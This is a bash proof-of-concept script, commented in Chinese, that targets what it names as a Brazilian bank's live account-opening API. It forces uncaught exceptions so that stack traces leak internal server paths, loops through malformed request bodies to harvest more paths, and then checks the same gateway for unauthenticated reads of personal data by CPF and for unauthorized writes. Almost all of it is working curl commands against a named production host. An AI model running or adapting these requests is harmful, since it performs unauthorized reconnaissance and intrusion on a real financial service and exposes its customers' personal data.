#!/usr/bin/env bash
# Facaparte 开户后端 /cadastros —— Express 未捕获异常堆栈泄露复现
# 用法: ./facaparte_cadastros_stackleak.sh
set -u
BASE="https://api.sisbr.com.br/sicoob/externo/faca-parte/publico/v3"
HDR="client_id: faca-parte-externo"

echo "== [0] (可选) 从线上 H5 bundle 重提 client_id / urlApi / contextApi =="
# 版本变更时先跑：BUNDLE_URL 换成当前 main-es2015.<hash>.js
BUNDLE_URL="https://fap-webview.sicoob.com.br/fap-webview/facaparte/main-es2015.<hash>.js"
# curl -sS --noproxy "*" "$BUNDLE_URL" | grep -oE '\{production:[^}]*\}' | head -5
# 期望: urlApi:"https://api.sisbr.com.br/sicoob/externo" contextApi:"/faca-parte/publico/v3" client_id:"faca-parte-externo"

echo
echo "== [1] 一发定性：空 JSON 触发未捕获 TypeError =="
curl -sk --noproxy '*' -D- -X POST "$BASE/cadastros" \
  -H "$HDR" \
  -H 'Content-Type: application/json' \
  --data '{}'
echo
# 成立判据:
#   HTTP/1.1 500 Internal Server Error
#   Content-Type: text/html; charset=utf-8
#   <pre>TypeError: Cannot read properties of undefined (reading 'tipoConta')
#    at /opt/app-root/src/controllers/cadastroController.js:202:35
#    at Layer.handle [as handle_request] (.../express/lib/router/layer.js:95:5)
#    at /opt/app-root/src/services/interceptService.js:38:5
#    at multipart (.../node_modules/connect-multiparty/index.js:49:27)</pre>

echo
echo "== [2] 变体：换 body 形状，看是否泄露其它 controller/service 路径 =="
for B in '{}' '{"proponente":null}' '{"tipoConta":{}}' '[]' 'null'; do
  echo "--- body=$B"
  curl -sk --noproxy '*' -o /tmp/fp_r.html -w '[http %{http_code} %{content_type}] ' \
    -X POST "$BASE/cadastros" -H "$HDR" -H 'Content-Type: application/json' --data "$B"
  echo
  grep -oE '/opt/app-root/src[^<]*' /tmp/fp_r.html | sed 's/&nbsp;//g' | head -8
  sleep 2
done

echo
echo "== [3] 同网关横向对照（零鉴权，详见同系列条目）=="
# 只读 PII（需合法校验位 CPF）
curl -sk --noproxy '*' -o /dev/null -w '  GET  /receitas/<CPF> -> %{http_code} %{content_type}\n' \
  "$BASE/receitas/11144477735?forcarConsulta=false" -H "$HDR"
# 未授权写
curl -sk --noproxy '*' -o /dev/null -w '  POST /acoes/registros -> %{http_code}\n' \
  -X POST "$BASE/acoes/registros" -H "$HDR" -H 'Content-Type: application/json' -d '{"registro":"probe"}'
# 字典 / 套餐费率
curl -sk --noproxy '*' -o /dev/null -w '  POST /cidades -> %{http_code} %{size_download}B\n' \
  -X POST "$BASE/cidades" -H "$HDR"
curl -sk --noproxy '*' -o /dev/null -w '  GET  /cooperativas/1/1/pacotes?idProponente=1 -> %{http_code} %{size_download}B\n' \
  "$BASE/cooperativas/1/1/pacotes?idProponente=1" -H "$HDR"